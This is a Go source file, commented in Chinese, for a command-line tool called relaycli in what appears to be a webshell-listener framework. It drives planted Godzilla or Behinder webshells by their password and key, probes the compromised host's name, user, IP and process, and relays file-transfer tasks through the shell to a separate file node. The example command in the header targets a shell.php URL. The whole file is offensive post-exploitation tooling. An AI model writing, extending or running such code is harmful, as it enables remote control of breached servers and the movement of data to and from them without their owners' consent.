// Command relaycli 是不经 master 直接跑一次 0xA5/0xA6 中继的联调工具。
//
// 它复用监听器节点的全部实现（台账 / 引擎 / 文件节点路由表），只是把
// 「master 下发任务」换成命令行：
//
//	relaycli -data ./node-data -url http://192.0.2.10:8888/shell.php \
//	    -pass 'pass' -key CHANGE_ME_KEY -codec PHP_XOR_BASE64 \
//	    -fs-addr 192.0.2.10:27003 -fs-routes '/abcdefgh/e517...,...,...' \
//	    -task 0xA5 -content '192.0.2.10:27003|<凭据>|a.bin|/tmp/'
//
// 凭据来源：master 的 GrantTransfer（或 tools/fsctl grant pull/push）。
package main

import (
	"context"
	"flag"
	"fmt"
	"os"
	"strings"
	"time"

	"xuantong/webshelllistener/bridge"
	"xuantong/webshelllistener/engines"
	_ "xuantong/webshelllistener/engines/behinder"
	bhcodec "xuantong/webshelllistener/engines/behinder/codec"
	_ "xuantong/webshelllistener/engines/godzilla"
)

func main() {
	dataDir := flag.String("data", "node-data", "节点数据目录")
	url := flag.String("url", "", "webshell 地址")
	pass := flag.String("pass", "", "webshell 密码")
	key := flag.String("key", "", "webshell 密钥（冰蝎可留空：密钥由口令派生）")
	engine := flag.String("engine", "godzilla", "引擎：godzilla / behinder")
	codec := flag.String("codec", "PHP_XOR_BASE64", "加密器（冰蝎填脚本类型 php/jsp/aspx/asp）")
	enc := flag.String("enc", "auto", "字符集（auto=探测代码页）")
	fsAddr := flag.String("fs-addr", "", "文件节点数据面地址（host:port）")
	fsRoutes := flag.String("fs-routes", "", "文件节点路由（逗号分隔，顺序同 config.json 的 routes）")
	infoOnly := flag.Bool("info", false, "只探测主机信息（主机名/本地 IP/账户/PID）并打印")
	task := flag.String("task", "", "0xA5 | 0xA6")
	content := flag.String("content", "", "任务内容（与 master 下发的完全一致）")
	timeout := flag.Duration("t", 10*time.Minute, "超时")
	flag.Parse()

	// 冰蝎的密钥由口令派生，可以不传 -key；哥斯拉必须给
	needKey := !strings.EqualFold(*engine, "behinder")
	if *url == "" || *pass == "" || (needKey && *key == "") || (!*infoOnly && (*task == "" || *content == "")) {
		fmt.Fprintln(os.Stderr, "缺少必填参数（-url -pass [-key] -task -content）")
		flag.Usage()
		os.Exit(2)
	}

	node, err := bridge.NewNode(*dataDir)
	if err != nil {
		fail("初始化节点失败：" + err.Error())
	}
	defer node.Store().CloseAll()

	// 主机台账按地址幂等：同地址重复跑不会越攒越多
	hostID := "h-cli"
	cred := engines.Credentials{Pass: *pass, Key: *key, Codec: *codec, Encoding: *enc}
	if strings.EqualFold(*engine, "behinder") {
		// 冰蝎只有口令：密钥 = md5(口令)[:16]，脚本类型缺省按 URL 后缀推断
		if cred.Key == "" {
			cred.Key = bhcodec.KeyFromPass(*pass)
		}
		if cred.Codec == "" || cred.Codec == "PHP_XOR_BASE64" {
			if l, err := bhcodec.DetectLangFromURL(*url); err == nil {
				cred.Codec = string(l)
			}
		}
	}
	if err := node.Store().Add(&engines.Host{
		ID:     hostID,
		Engine: *engine,
		Addr:   *url,
		Cred:   cred,
	}); err != nil {
		fail("登记主机失败：" + err.Error())
	}
	if *fsAddr != "" {
		var routes []string
		for _, r := range strings.Split(*fsRoutes, ",") {
			if strings.TrimSpace(r) != "" {
				routes = append(routes, strings.TrimSpace(r))
			}
		}
		if err := node.Files().Add(*fsAddr, routes, "relaycli"); err != nil {
			fail("登记文件节点失败：" + err.Error())
		}
	}

	ctx, cancel := context.WithTimeout(context.Background(), *timeout)
	defer cancel()

	if *infoOnly {
		info, err := node.ProbeInfo(ctx, hostID)
		if err != nil {
			fail("探测失败：" + err.Error())
		}
		for _, k := range []string{"hostname", "CurrentUser", "OsInfo", "ProcessArch", "LocalIp", "CurrentProcess", "CurrentDir", "FileRoot", "OsType"} {
			fmt.Printf("%-14s %s\n", k, info[k])
		}
		return
	}

	out, err := node.Relay(ctx, hostID, strings.TrimSpace(*task), *content)
	if err != nil {
		fail("中继失败：" + err.Error())
	}
	fmt.Println(out)
}

func fail(msg string) {
	fmt.Fprintln(os.Stderr, msg)
	os.Exit(1)
}
